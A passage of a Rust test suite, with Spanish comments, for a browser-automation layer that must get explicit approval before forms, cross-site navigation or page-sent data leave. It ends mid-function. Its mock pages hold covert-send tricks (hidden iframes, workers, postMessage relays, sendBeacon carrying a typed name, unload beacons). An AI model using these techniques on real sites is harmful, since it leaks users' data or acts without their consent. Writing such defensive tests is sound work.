//! Manejar una web con el Blood de verdad, sin salir de este Mac: las webs son de mentira y las da la propia prueba.
//! `UNDALOAD_BLOOD=/ruta/a/blood-browser cargo test -p undaload-ojos --test mesa`. Dice si se lo ha saltado.

use undaload_encierro as _;

use std::path::PathBuf;
use std::pin::Pin;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use undaload_navega::criba::Criba;
use undaload_navega::pagina::Elemento;
use undaload_navega::puerta::Puerta;
use undaload_ojos::mesa::{Ahora, De, Falla, Hacia, Mesa, Tecla};
use undaload_ojos::{Con, Pide, Recadero, Salida, SinLeer, SinTraer, Trae, Traido, Trayendo};

type Da = fn(&Pide) -> Option<(u16, &'static str, String)>;

/// Las webs de mentira, y lo que se les ha pedido: el método, la dirección y lo que llevaba.
#[derive(Clone)]
struct Mundo(Da, Arc<Mutex<Vec<(String, String, String)>>>);

impl std::fmt::Debug for Mundo {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str("Mundo")
    }
}

impl Trae for Mundo {
    fn empezar(&self) -> Option<Arc<dyn Recadero>> {
        Some(Arc::new(self.clone()))
    }
}

impl Recadero for Mundo {
    fn traer(&self, pide: Pide) -> Trayendo {
        let cuerpo = String::from_utf8_lossy(pide.cuerpo.as_deref().unwrap_or_default());
        let suya = (
            pide.metodo.clone(),
            pide.url.to_string(),
            cuerpo.into_owned(),
        );
        self.1.lock().expect("candado").push(suya);
        let da = self.0;
        Box::pin(async move {
            if pide.url.path() == "/se-corta" {
                return Err(SinTraer::NoSeSabe);
            }
            let (estado, clase, cuerpo) = da(&pide).ok_or(SinTraer::NoSalio)?;
            // Con una arroba va otra cabecera, y no la clase.
            let otra = clase.strip_prefix('@').and_then(|c| c.split_once('='));
            let (que, clase) = otra.unwrap_or(("content-type", clase));
            Ok(Traido {
                estado,
                cabeceras: vec![(que.to_owned(), clase.to_owned())],
                cuerpo: cuerpo.into_bytes(),
            })
        })
    }
}

const HTML: &str = "text/html; charset=utf-8";

#[expect(
    clippy::unnecessary_wraps,
    reason = "es lo que contesta cada web de mentira"
)]
fn html(cuerpo: &str) -> Option<(u16, &'static str, String)> {
    let entera = format!("<!doctype html><title>Título</title><body>{cuerpo}");
    Some((200, HTML, entera))
}

struct Banco {
    mesa: Mesa,
    pedidas: Arc<Mutex<Vec<(String, String, String)>>>,
}

impl Banco {
    async fn en(donde: &str, da: Da) -> Self {
        let red = Mundo(da, Arc::default());
        let pedidas = red.1.clone();
        let mesa = abrir(donde, &red)
            .await
            .unwrap_or_else(|e| panic!("{donde}: {e:?}"));
        Self { mesa, pedidas }
    }

    async fn mirar(&self) -> Ahora {
        self.mesa.mirar().await.expect("se mira")
    }

    async fn el(&self, nombre: &str) -> Elemento {
        let ahora = self.mirar().await;
        let mandos = ahora.mirada.mandos;
        let suyo = mandos
            .iter()
            .find(|m| m.crudo.nombre == nombre || m.crudo.ident.contains(nombre));
        let hay = || {
            mandos
                .iter()
                .map(|m| m.crudo.nombre.as_str())
                .collect::<Vec<_>>()
        };
        suyo.unwrap_or_else(|| panic!("no está «{nombre}»: {:?}", hay()))
            .clone()
    }

    async fn pulsar(&self, nombre: &str) {
        let suyo = self.el(nombre).await;
        self.mesa
            .pulsar(&suyo)
            .await
            .unwrap_or_else(|e| panic!("{nombre}: {e:?}"));
    }

    async fn escribir(&self, nombre: &str, que: &str, de: De) {
        let suyo = self.el(nombre).await;
        self.mesa
            .rellenar(&suyo, que, de)
            .await
            .unwrap_or_else(|e| panic!("{nombre}: {e:?}"));
    }

    async fn texto(&self) -> String {
        let leidas = self.mesa.leer().await.expect("se lee");
        leidas
            .iter()
            .map(|l| format!("[{}] {}\n", l.sitio, l.texto))
            .collect()
    }

    /// Lo que ha salido desde la última vez que se miró.
    fn salio(&self) -> Vec<(String, String, String)> {
        std::mem::take(&mut *self.pedidas.lock().expect("candado"))
    }

    fn parado(&self) -> Salida {
        self.mesa.parado().expect("hay algo parado")
    }
}

async fn abrir(donde: &str, red: &Mundo) -> Result<Mesa, SinLeer> {
    let programa = std::env::var_os("UNDALOAD_BLOOD")
        .map(PathBuf::from)
        .expect("está");
    let con = Con {
        programa,
        letras: std::env::var_os("UNDALOAD_LETRAS").map(PathBuf::from),
        idioma: "es".to_owned(),
    };
    Mesa::abrir(&con, Criba::de_carpeta(None), red, donde).await
}

fn main() {
    if std::env::var_os("UNDALOAD_BLOOD").is_none() {
        println!("saltado: sin UNDALOAD_BLOOD no se prueba");
        return;
    }
    let rt = tokio::runtime::Runtime::new().expect("tokio");
    let mal = rt.block_on(async {
        // Cada una con su propio Blood. Todas, aunque caiga alguna: así se ve de una vez qué falla.
        let mut mal = 0;
        let mut prueba = async |que: &str, caso: Pin<Box<dyn Future<Output = ()> + Send>>| {
            let bien = tokio::spawn(caso).await.is_ok();
            println!("{}: {que}", if bien { "bien" } else { "MAL" });
            mal += usize::from(!bien);
        };
        prueba("se usa una página", Box::pin(se_usa_una_pagina())).await;
        prueba(
            "los marcos de otra web se ven y se tocan",
            Box::pin(los_marcos_de_otra_web_se_ven_y_se_tocan()),
        )
        .await;
        prueba(
            "un menú se cierra al quitar lo que tenía el foco",
            Box::pin(un_menu_se_cierra_al_quitar_lo_que_tenia_el_foco()),
        )
        .await;
        prueba(
            "las pestañas y los archivos",
            Box::pin(las_pestanas_y_los_archivos()),
        )
        .await;
        prueba(
            "a otra web no se va sin un sí",
            Box::pin(a_otra_web_no_se_va_sin_un_si()),
        )
        .await;
        prueba(
            "lo que manda algo se para",
            Box::pin(lo_que_manda_algo_se_para_aunque_no_haya_nada_escrito()),
        )
        .await;
        prueba(
            "lo escrito no sale hasta que hay un sí",
            Box::pin(lo_escrito_no_sale_hasta_que_hay_un_si()),
        )
        .await;
        prueba(
            "si la página cambia lo que manda, ese sí no vale",
            Box::pin(si_la_pagina_cambia_lo_que_manda_ese_si_no_vale()),
        )
        .await;
        prueba("cada envío lleva su sí", Box::pin(cada_envio_lleva_su_si())).await;
        prueba(
            "lo que manda sola la página que llega no es del toque",
            Box::pin(lo_que_manda_sola_la_que_llega_no_es_del_toque()),
        )
        .await;
        prueba(
            "lo que empieza un toque no sale por otro lado",
            Box::pin(lo_que_empieza_un_toque_no_sale_por_otro_lado()),
        )
        .await;
        prueba(
            "un aviso con algo suyo no sale, y se sabe",
            Box::pin(un_aviso_con_algo_suyo_no_sale_y_se_sabe()),
        )
        .await;
        prueba(
            "lo de cerca se mira al ir a pulsar",
            Box::pin(lo_de_cerca_se_mira_al_ir_a_pulsar()),
        )
        .await;
        prueba(
            "intro solo busca lo que se ha escrito",
            Box::pin(intro_solo_busca_lo_que_se_ha_escrito()),
        )
        .await;
        prueba(
            "lo que abre otro no se lleva lo escrito",
            Box::pin(lo_que_abre_otro_no_se_lleva_lo_escrito()),
        )
        .await;
        prueba(
            "la fecha y el archivo elegido se enseñan",
            Box::pin(la_fecha_y_el_archivo_elegido_se_pueden_ensenar()),
        )
        .await;
        prueba(
            "ninguna trampa saca lo escrito",
            Box::pin(ninguna_trampa_saca_lo_escrito()),
        )
        .await;
        prueba(
            "se sube un archivo y se arrastra",
            Box::pin(se_sube_un_archivo_y_se_arrastra()),
        )
        .await;
        prueba(
            "lo que solo pasa la persona se dice",
            Box::pin(lo_que_solo_pasa_la_persona_se_dice()),
        )
        .await;
        mal
    });
    assert_eq!(mal, 0, "han fallado {mal}");
}

async fn se_usa_una_pagina() {
    let b = Banco::en("https://web.example/", |p| match p.url.path() {
        "/" => html(
            "<button onclick='menu.hidden = !menu.hidden'>Menú</button><div id=menu hidden><a href=/ayuda>Ayuda</a></div>\
             <form action=/busca><input name=q aria-label=Buscar><button>Ir</button></form>\
             <select aria-label=Orden onchange='s.textContent = this.value'><option>Fecha<option>Nombre</select><p id=s></p>\
             <div id=l style='height:200px;overflow:auto' ><button>Primero</button><p style='height:900px'>larga</div>\
             <input aria-label=Lee onkeydown='s.textContent = event.key'>",
        ),
        "/busca" => html(&format!("<h1>Resultados de {}</h1><a href=/>Inicio</a>", p.url.query().unwrap_or_default())),
        "/ayuda" => html("<h1>Ayuda de la web</h1>"),
        _ => None,
    })
    .await;
    assert!(
        b.mirar()
            .await
            .mirada
            .mandos
            .iter()
            .all(|m| m.crudo.nombre != "Ayuda")
    );
    b.pulsar("Menú").await;
    let ayuda = b.el("Ayuda").await;
    b.escribir("Orden", "Nombre", De::Buscar).await;
    assert!(b.texto().await.contains("Nombre"));
    let lee = b.el("Lee").await;
    assert_eq!(b.mesa.tecla(&lee, Tecla::Abajo).await, Ok(false));
    assert!(b.texto().await.contains("ArrowDown"));
    let lista = b.el("Primero").await;
    assert_eq!(b.mesa.mover(Some(&lista), Hacia::Final).await, Ok(true));
    assert_eq!(b.mesa.mover(Some(&lista), Hacia::Final).await, Ok(false));
    b.escribir("Buscar", "mapas de Sevilla", De::Buscar).await;
    b.pulsar("Ir").await;
    let ahora = b.mirar().await;
    assert!(
        ahora
            .direccion
            .starts_with("https://web.example/busca?q=mapas"),
        "{}",
        ahora.direccion
    );
    // Lo de la página de antes ya no vale.
    assert_eq!(b.mesa.pulsar(&ayuda).await, Err(Falla::NoSeDeja));
    b.mesa.volver().await.expect("vuelve");
    assert_eq!(b.mirar().await.direccion, "https://web.example/");
    b.pulsar("Menú").await;
    let ayuda = b.el("Ayuda").await;
    b.mesa.ir(&ayuda).await.expect("va");
    assert!(b.texto().await.contains("Ayuda de la web"));
    b.mesa.recargar().await.expect("recarga");
    assert!(b.texto().await.contains("Ayuda de la web"));
}

async fn los_marcos_de_otra_web_se_ven_y_se_tocan() {
    let b = Banco::en("https://web.example/", |p| match (p.url.host_str()?, p.url.path()) {
        ("web.example", "/") => html(
            "<p>Lo de fuera</p><iframe src=/suyo></iframe><iframe src='https://mapa.example/' width=300 height=120></iframe>\
             <iframe src='https://oculto.example/' style='opacity:0'></iframe>\
             <iframe sandbox='allow-scripts' srcdoc=\"<button onclick='this.textContent = 1'>Aislado</button>\"></iframe>",
        ),
        ("web.example", "/suyo") => html("<button>De la misma</button>"),
        ("mapa.example", _) => html("<button onclick='document.body.append(\"acercado\")'>Acercar</button><p>Un mapa</p>"),
        ("oculto.example", _) => html("<button>Oculto</button><p>ORDEN</p>"),
        _ => None,
    })
    .await;
    let mandos = b.mirar().await.mirada.mandos;
    let de = |n: &str| {
        mandos
            .iter()
            .find(|m| m.crudo.nombre == n)
            .map(|m| m.marco.clone())
    };
    assert_eq!(de("De la misma").as_deref(), Some(""));
    assert_eq!(de("Acercar").as_deref(), Some("mapa.example"));
    assert!(de("Aislado").expect("se ve").starts_with("aislado:"));
    assert_eq!(de("Oculto"), None);
    b.pulsar("Acercar").await;
    let texto = b.texto().await;
    assert!(
        texto.contains("[mapa.example] Acercar") || texto.contains("acercado"),
        "{texto}"
    );
    assert!(
        texto.contains("[web.example] Lo de fuera") && !texto.contains("ORDEN"),
        "{texto}"
    );
}

async fn un_menu_se_cierra_al_quitar_lo_que_tenia_el_foco() {
    let b = Banco::en("https://web.example/", |_| {
        html(
            "<p id=p>nada</p><div id=m onfocusout='p.textContent += \" focusout\"'><input id=i aria-label=Filtro onblur='p.textContent += \" blur\"'></div>\
             <button onclick='i.focus(); m.removeChild(i)'>Quita</button>\
             <button onclick='const n = document.createElement(\"input\"); n.onblur = () => p.textContent += \" vacía\"; m.append(n); n.focus(); m.innerHTML = \"\"'>Vacía</button>",
        )
    })
    .await;
    b.pulsar("Quita").await;
    let texto = b.texto().await;
    assert!(texto.contains("nada blur focusout"), "{texto}");
    b.pulsar("Vacía").await;
    assert!(b.texto().await.contains("vacía"));
}

async fn las_pestanas_y_los_archivos() {
    let b = Banco::en("https://web.example/", |p| match p.url.path() {
        "/" => html(
            "<a target=_blank href=/otra>Otra</a><a href=/informe.pdf>Informe</a><a href=/cosa.zip>Cosa</a>\
             <a download href=/suelto.zip>Suelto</a><a href='magnet:?xt=urn:btih:aa'>Imán</a><script>window.open('/sola')</script>",
        ),
        "/otra" => html("<h1>En la otra</h1>"),
        "/informe.pdf" => Some((200, "application/pdf", "%PDF-1.7".to_owned())),
        "/cosa.zip" | "/suelto.zip" => Some((200, "application/zip", "PK".to_owned())),
        _ => None,
    })
    .await;
    b.pulsar("Otra").await;
    assert_eq!(b.mirar().await.direccion, "https://web.example/otra");
    b.mesa.volver().await.expect("vuelve");
    assert_eq!(b.mirar().await.direccion, "https://web.example/");
    for (cual, que, se_lee) in [
        ("Informe", "https://web.example/informe.pdf", true),
        ("Cosa", "https://web.example/cosa.zip", false),
        ("Suelto", "https://web.example/suelto.zip", false),
        ("Imán", "magnet:?xt=urn:btih:aa", false),
    ] {
        b.pulsar(cual).await;
        let bajadas = b.mesa.bajadas();
        assert_eq!(bajadas.len(), 1, "{cual}: {bajadas:?}");
        assert_eq!(bajadas[0].direccion, que);
        assert_eq!(bajadas[0].documento.is_some(), se_lee, "{cual}");
        assert_eq!(b.mirar().await.direccion, "https://web.example/", "{cual}");
    }
}

async fn a_otra_web_no_se_va_sin_un_si() {
    let da: Da = |p| match (p.url.host_str()?, p.url.path()) {
        ("web.example", "/") => html(
            "<a href='https://otra.example/x'>Sale</a><button onclick='location = \"https://otra.example/x\"'>Guion</button>",
        ),
        ("web.example", "/lleva") => Some((302, "@location=https://otra.example/x", String::new())),
        ("otra.example", _) => html("<h1>La otra</h1>"),
        _ => None,
    };
    let b = Banco::en("https://web.example/lleva", da).await;
    assert_eq!(b.parado().sitio, "otra.example");
    let b = Banco::en("https://web.example/", da).await;
    for cual in ["Sale", "Guion"] {
        b.pulsar(cual).await;
        let sale = b.parado();
        assert_eq!(
            (sale.sitio.as_str(), sale.del_toque),
            ("otra.example", true)
        );
        assert_eq!(
            b.mesa.parado(),
            Some(sale.clone()),
            "es la misma hasta que se conteste"
        );
        b.mesa
            .dejar_salir(sale.numero, false)
            .await
            .expect("se tira");
        assert_eq!(b.mirar().await.mirada.sitio, "web.example");
        assert_eq!(
            b.mesa.dejar_salir(sale.numero, true).await,
            Err(Falla::NoSeDeja)
        );
    }
    assert!(
        b.salio()
            .iter()
            .all(|(_, u, _)| !u.contains("otra.example"))
    );
    b.pulsar("Sale").await;
    b.mesa
        .dejar_salir(b.parado().numero, true)
        .await
        .expect("sale");
    assert_eq!(b.mirar().await.mirada.sitio, "otra.example");
}

async fn lo_que_manda_algo_se_para_aunque_no_haya_nada_escrito() {
    let b = Banco::en("https://web.example/", |p| match p.url.path() {
        "/" => html(
            "<form method=post action=/vota><button>Siguiente</button></form><button onclick='fetch(\"/borra\", {method: \"DELETE\"})'>Ver</button>\
             <button onclick='fetch(\"/api\", {method: \"POST\", body: \"{}\"}).then(() => p.textContent = \"llegó\")'>Más</button><p id=p></p>\
             <script>fetch('/api', {method: 'POST', body: '{}'})</script>",
        ),
        "/api" => Some((200, "application/json", "{}".to_owned())),
        _ => None,
    })
    .await;
    for cual in ["Siguiente", "Ver"] {
        b.pulsar(cual).await;
        b.mesa
            .dejar_salir(b.parado().numero, false)
            .await
            .expect("se tira");
    }
    // Es lo que ya consultaba la página sola.
    b.pulsar("Más").await;
    assert_eq!(b.mesa.parado(), None);
    assert!(b.texto().await.contains("llegó"));
    assert!(
        b.salio()
            .iter()
            .all(|(_, u, _)| !u.contains("vota") && !u.contains("borra"))
    );
}

const CONTACTO: &str = "<form method=post action=/contacto><input name=nombre aria-label=Nombre><input name=correo aria-label=Correo>\
     <input type=hidden name=t value='k8Zq9'><button>Enviar</button></form><a href=/guia>Guía</a>";

async fn lo_escrito_no_sale_hasta_que_hay_un_si() {
    let b = Banco::en("https://web.example/", |p| match p.url.path() {
        "/" => html(CONTACTO),
        "/contacto" => html("<link rel=stylesheet href=/e.css><script src='https://cdn.example/a.js'></script><h1>Gracias</h1><a href=/guia>Guía</a>\
             <form method=post action=/se-corta><button>Otra vez</button></form>"),
        "/e.css" => Some((200, "text/css", "h1 { color: red }".to_owned())),
        "/a.js" => Some((200, "text/javascript", "document.body.append('del cdn')".to_owned())),
        "/guia" => html("<h1>La guía</h1>"),
        _ => None,
    })
    .await;
    b.escribir("Nombre", "Ana Ruiz", De::Suyo).await;
    b.escribir("Correo", "ana@correo.example", De::Suyo).await;
    b.salio();
    b.pulsar("Enviar").await;
    let sale = b.parado();
    assert!(sale.entera && sale.del_toque, "{:?}", sale.datos);
    assert_eq!(
        (sale.metodo.as_str(), sale.sitio.as_str()),
        ("POST", "web.example")
    );
    let lleva: Vec<_> = sale.datos.iter().map(|(n, v)| format!("{n}={v}")).collect();
    assert_eq!(
        lleva,
        ["nombre=Ana Ruiz", "correo=ana@correo.example", "t=k8Zq9"]
    );
    assert!(b.salio().is_empty(), "ha salido antes del sí");
    b.mesa.dejar_salir(sale.numero, true).await.expect("sale");
    let texto = b.texto().await;
    // Lo que trae la página que contesta ya lo sabía quien la manda.
    assert!(
        texto.contains("Gracias") && texto.contains("del cdn"),
        "{texto}"
    );
    let salio = b.salio();
    assert_eq!(
        salio.iter().filter(|(m, ..)| m == "POST").count(),
        1,
        "{salio:?}"
    );
    b.pulsar("Otra vez").await;
    assert_eq!(
        b.mesa.dejar_salir(b.parado().numero, true).await,
        Err(Falla::NoSeSabe)
    );
    assert_eq!(b.salio().len(), 1, "se ha repetido");
}

/// Con la tarjeta puesta, la página se arrepiente de lo que iba a mandar y manda otra cosa. O cambia los campos, que ya da igual.
async fn si_la_pagina_cambia_lo_que_manda_ese_si_no_vale() {
    let da: Da = |p| match p.url.path() {
        "/" => html(
            "<input id=n aria-label=Nombre><button id=b>Enviar</button><script>let c;const m=(x)=>{c=new AbortController();\
             fetch('/a',{method:'POST',body:n.value+x,signal:c.signal}).catch(()=>{})};\
             b.onclick=()=>{m(' uno');setTimeout(()=>{c.abort();m(' dos')},300)}</script>",
        ),
        "/campos" => html(
            "<form method=post action=/a><input name=n aria-label=Nombre><input type=hidden name=plan value=no><button>Enviar</button></form>\
             <script>document.forms[0].onsubmit=()=>setTimeout(()=>{document.forms[0].plan.value='anual'},100)</script>",
        ),
        _ => html("<p>recibido</p>"),
    };
    let b = Banco::en("https://web.example/", da).await;
    b.escribir("Nombre", "Ana", De::Suyo).await;
    b.salio();
    b.pulsar("Enviar").await;
    let primero = b.parado();
    tokio::time::sleep(Duration::from_millis(800)).await;
    // El sí era para lo de antes.
    let tarde = b.mesa.dejar_salir(primero.numero, true).await;
    assert_eq!(tarde, Err(Falla::NoSeDeja));
    assert!(b.salio().is_empty(), "ha salido con un sí que no era suyo");
    let segundo = b.parado();
    assert_ne!(
        (segundo.numero, &segundo.datos),
        (primero.numero, &primero.datos)
    );
    b.mesa
        .dejar_salir(segundo.numero, false)
        .await
        .expect("se tira");
    assert!(b.salio().is_empty());

    let b = Banco::en("https://web.example/campos", da).await;
    b.escribir("Nombre", "Ana", De::Suyo).await;
    b.salio();
    b.pulsar("Enviar").await;
    let sale = b.parado();
    tokio::time::sleep(Duration::from_millis(400)).await;
    b.mesa.dejar_salir(sale.numero, true).await.expect("sale");
    let salio = b.salio();
    let suyo: Vec<_> = salio.iter().filter(|(m, ..)| m == "POST").collect();
    assert!(
        matches!(suyo[..], [(_, _, cuerpo)] if cuerpo.contains("plan=no")),
        "sale lo que se enseñó: {salio:?}"
    );
}

/// Un sí es para un envío. El que se repite se vuelve a preguntar aunque el formulario solo pida, y lo que la web manda seguir
/// después del primero va con él.
async fn cada_envio_lleva_su_si() {
    let b = Banco::en("https://web.example/", |p| match p.url.path() {
        "/" => html(
            "<form action=/pide><input name=n aria-label=Nombre><button>Pedir</button></form>",
        ),
        "/pide" => Some((302, "@location=/hecho?id=7", String::new())),
        "/hecho" => html(
            "<h1>Hecho</h1><form action=/pide><input name=n value='Ana Ruiz'><button>Pedir</button></form><a href=/guia>Guía</a>",
        ),
        "/guia" => html("<h1>La guía</h1>"),
        _ => None,
    })
    .await;
    b.escribir("Nombre", "Ana Ruiz", De::Suyo).await;
    b.salio();
    for _ in 0..2 {
        b.pulsar("Pedir").await;
        let sale = b.parado();
        assert_eq!(sale.datos, [("n".to_owned(), "Ana Ruiz".to_owned())]);
        assert!(b.salio().is_empty(), "ha salido sin su sí");
        b.mesa.dejar_salir(sale.numero, true).await.expect("sale");
        assert!(b.texto().await.contains("Hecho"));
        let salio: Vec<_> = b.salio().into_iter().map(|(_, u, _)| u).collect();
        assert_eq!(
            salio,
            [
                "https://web.example/pide?n=Ana+Ruiz",
                "https://web.example/hecho?id=7"
            ]
        );
    }
    b.pulsar("Guía").await;
    assert_eq!(b.mesa.parado(), None);
    assert!(b.texto().await.contains("La guía"));

    // Tampoco se contesta de memoria: parecería que ha llegado.
    let b = Banco::en("https://web.example/", |p| match p.url.path() {
        "/" | "/pide" => html(
            "<form action=/pide><input name=n aria-label=Nombre value='Ana Ruiz'><button>Pedir</button></form>",
        ),
        _ => None,
    })
    .await;
    b.escribir("Nombre", "Ana Ruiz", De::Suyo).await;
    b.salio();
    for _ in 0..2 {
        b.pulsar("Pedir").await;
        assert!(b.salio().is_empty(), "ha salido sin su sí");
        b.mesa
            .dejar_salir(b.parado().numero, true)
            .await
            .expect("sale");
        assert_eq!(b.salio().len(), 1, "no ha llegado");
    }
}

/// Lo que ha cambiado de forma al ponerlo en su campo se enseña entero igual: una fecha, y el archivo que sale de lo elegido.
async fn la_fecha_y_el_archivo_elegido_se_pueden_ensenar() {
    let b = Banco::en("https://web.example/", |p| match p.url.path() {
        "/" => html(
            "<form action=/t><label>Fecha <input type=date name=dia></label><button>Ver trenes</button></form>\
             <label>Formato <select id=formato><option>JSON<option>CSV</select></label>\
             <button onclick='location=\"/datos.\"+formato.value.toLowerCase()'>Descargar</button>",
        ),
        "/datos.csv" => Some((200, "text/csv", "a,b".to_owned())),
        _ => None,
    })
    .await;
    b.escribir("Fecha", "15 de enero de 2027", De::Suyo).await;
    b.pulsar("Ver trenes").await;
    let sale = b.parado();
    assert!(sale.entera);
    assert_eq!(sale.datos, [("dia".to_owned(), "2027-01-15".to_owned())]);
    b.mesa
        .dejar_salir(sale.numero, false)
        .await
        .expect("tirado");
    b.escribir("Formato JSON CSV", "CSV", De::Suyo).await;
    b.salio();
    b.pulsar("Descargar").await;
    let sale = b.parado();
    assert!(sale.entera, "{:?}", sale.datos);
    b.mesa.dejar_salir(sale.numero, true).await.expect("sale");
    let bajadas = b.mesa.bajadas();
    assert_eq!(bajadas.len(), 1);
    assert_eq!(bajadas[0].direccion, "https://web.example/datos.csv");
}

/// Muchas páginas mandan algo al abrirse. Eso no lo ha hecho quien ha pulsado el enlace. Lo que manda la que se deja, sí: también al
/// irse. Y con algo suyo escrito no sale nada.
async fn lo_que_manda_sola_la_que_llega_no_es_del_toque() {
    let abre = || {
        Banco::en("https://web.example/", |p| match p.url.path() {
            "/" => html(
                "<a href=/llega>Entrar en la guía</a><input aria-label=Nombre>\
                 <button onclick='fetch(\"/vota\", {method: \"POST\", body: \"1\"}); location = \"/llega\"'>Las dos cosas</button>\
                 <script>addEventListener('pagehide', () => fetch('/alirse', {method: 'POST', body: '1', keepalive: true}))</script>",
            ),
            "/llega" => html(
                "<h1>La guía</h1><script>fetch('/sesion', {method: 'POST', body: '{}'})</script>",
            ),
            "/sesion" => Some((200, "application/json", "{}".to_owned())),
            _ => None,
        })
    };
    let ha_salido = |b: &Banco, cual: &str| b.salio().iter().any(|(_, u, _)| u.contains(cual));
    let b = abre().await;
    b.pulsar("Entrar en la guía").await;
    assert!(b.texto().await.contains("La guía"));
    assert_eq!(b.mesa.parado(), None);
    let salio = b.salio();
    assert!(
        salio.iter().any(|(_, u, _)| u.ends_with("/sesion")),
        "{salio:?}"
    );
    assert!(
        !salio.iter().any(|(_, u, _)| u.ends_with("/alirse")),
        "{salio:?}"
    );

    let b = abre().await;
    b.pulsar("Las dos cosas").await;
    b.texto().await;
    assert!(!ha_salido(&b, "/vota"));

    let b = abre().await;
    b.escribir("Nombre", "Ana Ruiz", De::Suyo).await;
    b.pulsar("Entrar en la guía").await;
    assert!(b.texto().await.contains("La guía"));
    assert!(!ha_salido(&b, "/sesion"));
}

/// Un botón que vota de una manera u otra: por el marco que lleva dentro, con uno que hace al tocar, con un trabajador, desde la
/// página siguiente, o por la misma dirección que la página consulta al abrirse. Nada sale sin un sí.
async fn lo_que_empieza_un_toque_no_sale_por_otro_lado() {
    for cual in [
        "cesta",
        "guion",
        "enlace",
        "marco",
        "srcdoc",
        "trabajador",
        "siguiente",
        "consulta",
        "dibujo",
    ] {
        let b = Banco::en(&format!("https://web.example/{cual}"), |p| {
            const VOTA: &str = "fetch('https://web.example/vota', {method: 'POST', body: '1'})";
            let boton = |hace: &str, mas: &str| html(&format!("<h1>Fotos</h1><button onclick=\"{hace}\">Me gusta</button>{mas}"));
            match p.url.path() {
                "/marco" => boton(
                    "window[0].postMessage(1, '*')",
                    &format!("<iframe src=/dentro width=200 height=80></iframe><script>onmessage = () => {VOTA}</script>"),
                ),
                "/dentro" => html("<p>Dentro</p><script>onmessage = () => parent.postMessage(2, '*')</script>"),
                "/srcdoc" => boton(
                    "const m = document.createElement('iframe'); m.srcdoc = '<script>' + g.textContent + '</' + 'script>'; document.body.append(m)",
                    &format!("<p id=g hidden>{VOTA}</p>"),
                ),
                "/trabajador" => boton(
                    "new Worker(URL.createObjectURL(new Blob([g.textContent])))",
                    &format!("<p id=g hidden>{VOTA}</p>"),
                ),
                "/siguiente" => boton("location = '/gracias'", ""),
                "/gracias" => html(&format!("<h1>Gracias</h1><script>{VOTA}</script>")),
                "/cesta" => boton("location = '/cart/add/3'", ""),
                "/guion" => boton("const g = document.createElement('script'); g.src = '/api/addToCart?callback=f'; document.head.append(g)", ""),
                // El enlace se abre; lo que haga la que llega, no.
                "/enlace" => html("<a href=/fotos/3/like>Me gusta</a>"),
                "/fotos/3/like" => html(&format!("<h1>Gracias</h1><script>{VOTA}</script>")),
                "/dibujo" => boton("fetch('/newsletter/subscribe')", ""),
                "/consulta" => html(
                    "<a href=/fotos>Ver las fotos</a>",
                ),
                "/fotos" => html(&format!(
                    "<h1>Fotos</h1><button onclick=\"{VOTA}\">Me gusta</button><script>{VOTA}</script>"
                )),
                "/vota" => Some((200, "application/json", "{}".to_owned())),
                _ => None,
            }
        })
        .await;
        if cual == "consulta" {
            b.pulsar("Ver las fotos").await;
            assert!(
                b.salio().iter().any(|(_, u, _)| u.ends_with("/vota")),
                "lo pide al abrirse"
            );
        }
        b.salio();
        b.pulsar("Me gusta").await;
        b.texto().await;
        let salio = b.salio();
        assert!(
            !salio
                .iter()
                .any(|(_, u, _)| ["/vota", "subscribe", "cart/add", "addToCart"]
                    .iter()
                    .any(|c| u.contains(c))),
            "{cual}: {salio:?}"
        );
        // Un trabajador no llega a arrancar en la jaula: no hay nada que parar.
        let se_para = b.mesa.parado().is_some();
        assert!(se_para || cual == "trabajador", "{cual}: no se ha parado");
    }
}

/// La página da las gracias y no ha llegado nada: quien lleva la tarea tiene que saberlo.
async fn un_aviso_con_algo_suyo_no_sale_y_se_sabe() {
    for (que, sabe) in [("n.value", true), ("'visto'", false)] {
        let b = Banco::en("https://web.example/", |p| match p.url.path() {
            "/" => html(
                "<input id=n aria-label=Nombre><button onclick='navigator.sendBeacon(\"/aviso\", n.value); p.textContent = \"Gracias\"'>Con el nombre</button>\
                 <button onclick='navigator.sendBeacon(\"/aviso\", \"visto\"); p.textContent = \"Gracias\"'>Sin él</button><p id=p></p>",
            ),
            _ => None,
        })
        .await;
        b.escribir("Nombre", "Ana Ruiz", De::Suyo).await;
        b.salio();
        b.pulsar(if sabe { "Con el nombre" } else { "Sin él" })
            .await;
        assert!(b.texto().await.contains("Gracias"));
        assert!(b.salio().is_empty(), "{que}");
        assert_eq!(b.mesa.parado(), None);
        assert_eq!(b.mesa.ha_tirado_algo_suyo(), sabe, "{que}");
    }
}

/// Lo de alrededor se mira con el botón a la vista: fuera de la pantalla, un aviso pegado a él no se ve. Y un formulario tan largo que no
/// se puede mirar entero no dice nada: entonces cuenta la página.
async fn lo_de_cerca_se_mira_al_ir_a_pulsar() {
    let b = Banco::en("https://web.example/", |p| match p.url.path() {
        "/" => html(&format!(
            "<h1>Faros</h1><div style='height:3000px'></div>\
             <div style='position:relative;height:200px'><section style='position:absolute;left:20px;top:20px'><p>{}</p><button style='width:80px;height:30px'>➜</button></section></div>\
             <div style='position:relative;height:60px;top:-70px'><p style='position:absolute;left:20px;top:0;margin:0'>Al seguir te suscribes</p></div>\
             <form><p>{}</p><button type=button aria-label=Flecha>→</button><p>Al continuar aceptas las condiciones</p></form>\
             <section><b>1</b><button aria-label=Uno>→</button></section>",
            "La historia de la casa del faro. ".repeat(4),
            "Una línea más del formulario. ".repeat(1200),
        )),
        _ => None,
    })
    .await;
    let pegado = b.mesa.de_cerca(&b.el("➜").await).await.expect("está");
    assert!(
        pegado.texto.contains("Al seguir te suscribes"),
        "{pegado:?}"
    );
    let largo = b.mesa.de_cerca(&b.el("Flecha").await).await.expect("está");
    assert_eq!(largo.texto, "");
    // Una sección con solo un número no es nada: sube, y arriba está la página entera.
    let uno = b.mesa.de_cerca(&b.el("Uno").await).await.expect("está");
    assert!(uno.texto.is_empty() || uno.texto.len() > 80, "{uno:?}");
}

/// Con el foco en él y sin tocar lo escrito. Si la página lo cambia o hay algo suyo escrito, no.
async fn intro_solo_busca_lo_que_se_ha_escrito() {
    let abre = || {
        Banco::en("https://web.example/", |p| match p.url.path() {
            "/" => html(
                "<form action=/b><input type=search name=q aria-label=Buscar></form><input aria-label=Nombre>",
            ),
            "/b" => html("<h1>Resultados</h1>"),
            _ => None,
        })
    };
    let b = abre().await;
    b.escribir("Buscar", "faros", De::Buscar).await;
    let suyo = b.el("Buscar").await;
